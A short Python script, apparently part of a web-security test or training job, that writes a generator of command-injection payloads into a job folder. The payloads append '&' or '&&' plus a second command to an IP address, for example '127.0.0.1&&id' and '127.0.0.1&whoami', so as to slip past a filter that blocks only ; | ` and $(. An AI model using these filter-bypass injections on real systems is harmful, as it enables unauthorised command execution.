"""给 s2（命令注入）补一个能过的实现：用 && / & 等 WAF 未覆盖的分隔符。"""

import sys
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
JOB = Path(__file__).resolve().parent / "jobs" / "t13-web8"

S2 = '''"""Values for a shell argument field."""


def generate(n: int = 20) -> list[str]:
    """Separators the weak rule misses: & and && (it only blocks ; | ` $( )."""
    pairs = [
        ("127.0.0.1", "&", "id"),
        ("127.0.0.1", "&&", "id"),
        ("127.0.0.1", "&", "whoami"),
        ("127.0.0.1", "&&", "dir"),
        ("127.0.0.1", "&", "ver"),
        ("127.0.0.1", "&&", "set"),
        ("127.0.0.1", "&", "echo 1"),
        ("127.0.0.1", "&&", "echo 2"),
        ("127.0.0.1", "&", "cd ."),
        ("127.0.0.1", "&&", "cd .."),
    ]
    out = []
    for i in range(n):
        h, sep, cmd = pairs[i % len(pairs)]
        out.append(f"{h}{sep}{cmd}")
    return out
'''
(JOB / "base" / "cmdi.py").write_text(S2, encoding="utf-8")
print("s2 base written")
